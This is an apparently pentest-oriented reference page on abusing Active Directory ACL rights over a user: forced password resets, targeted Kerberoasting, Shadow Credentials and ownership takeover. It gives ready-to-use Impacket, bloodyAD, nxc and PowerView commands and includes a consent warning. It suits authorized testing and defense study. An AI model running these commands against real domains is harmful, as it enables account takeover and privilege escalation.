---
title: Abuse ACL Access over User
description: Use access rights over a user to take over that user account.
categories: [Active Directory, Privilege Escalation]
tags: [Active Directory, Privilege Escalation, Lateral Movement, ACL Abuse]
weight: 2
---

## Force Change Password
The most naive method is to simply change that user's password. With `ForceChangePassword` access, which is included with `GenericAll` access on a user, we should be able to change that user's password without knowing their current password.

{{% alert title="Note" %}}
Changing an account's password is considered **destructive** to the environment due to the potential disruption it may cause. With the account's password changed, users may not be able to log in. If the account is a service account, the service can become unavailable. During real-life engagements, only use this technique if written consent from the client is obtained.
{{% /alert %}}

### Linux Perspective
From the Linux perspective, we can use the `net` command that is part of the Samba toolkit or `bloodyAD` to achieve this.
```bash
# Password for attacking user will be prompted
net rpc password <target_user> -U <domain>/<username> -S <dc_ip>
```
```bash
bloodyAD --host <dc_ip> -d <domain> -u <username> -p <password> set password svc_sql <new_password>
```
```bash
nxc smb <dc_host> -u <username> -p <password> -M change-password -o USER=<target_user> NEWPASS=<new_password>
```
```bash
changepasswd.py '<domain>/<target_user>@<dc_host>' -no-pass -altuser '<domain>/<username>' -altpass '<password>' -reset -newpass '<new_password>'
```

### Windows Perspective
We may use PowerView's `Set-DomainUserPassword` function to reset the target's password.
```powershell
Import-Module .\PowerView.ps1
$NewPassword = ConvertTo-SecureString <new_password> -AsPlainText -Force
Set-DomainUserPassword -Identity <target_user> -AccountPassword $NewPassword
```

## Targeted Kerberoasting
We can leverage the ability to write the target user's `servicePrincipalName` property (`GenericAll` or `GenericWrite` access required) to create a fake SPN and Kerberoast it like a normal service account and recover the target user's password via offline cracking. However, our ability to recover the plaintext password depends on the user's password strength.

Check out the article on [Kerberoasting]({{< relref "/docs/active_directory/movement/kerberos/kerberoast/#targeted-kerberoasting">}}) for more details.

## Shadow Credentials
If the attacker has the appropriate permission to overwrite the `msDS-KeyCredentialLink` attribute of an account, **Shadow Credentials** may be used to obtain a TGT for the target account by leveraging PKINIT. Furthermore, [UnPAC-the-hash]({{< relref "/docs/active_directory/movement/adcs/unpac_the_hash/">}}) may be used to obtain the account's NT hash.

See this dedicated article on [Shadow Credentials]({{< relref "/docs/active_directory/movement/acl_abuse/shadow_cred/">}}) to learn more.

## Modify Ownership
If we have `WriteOwner` over a user account, we can normally take ownership as the principal exercising that right, then modify the DACL to grant access. Assigning an arbitrary new owner requires additional privileges. An `OWNER RIGHTS` ACE can restrict an owner's implicit DACL-write access, so ownership alone does not guarantee full control.

### Linux Perspective
We use `owneredit.py` from Impacket to change the ownership of the user to an account we control.
```bash
owneredit.py -action write -new-owner <username> -target <target_user> <domain>/<username>:<password>
```
We then use `dacledit.py` from Impacket to give our user full control over the target user.
```bash
dacledit.py -action 'write' -rights 'FullControl' -principal <username> -target <target_user> <domain>/<username>:<password>
```

### Windows Perspective
The PowerView function `Set-DomainObjectOwner` may be used to change the ownership of a user object from a domain-joined Windows machine. It must be run from a process in the context of the user who has access to modify ownership information over the target user, or we can supply a PSCredential object instead.
```powershell
$SecPassword = ConvertTo-SecureString '<password>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('<domain>\<username>', $SecPassword)
Set-DomainObjectOwner -Credential $Cred -TargetIdentity '<target_user>' -OwnerIdentity '<username>'
```

We then use the `Add-DomainObjectAcl` function from PowerView to give our user `GenericAll` access to the target user object.
```powershell
Add-DomainObjectAcl -Credential $Cred -TargetIdentity <target_user> -PrincipalIdentity <username> -Rights All
```
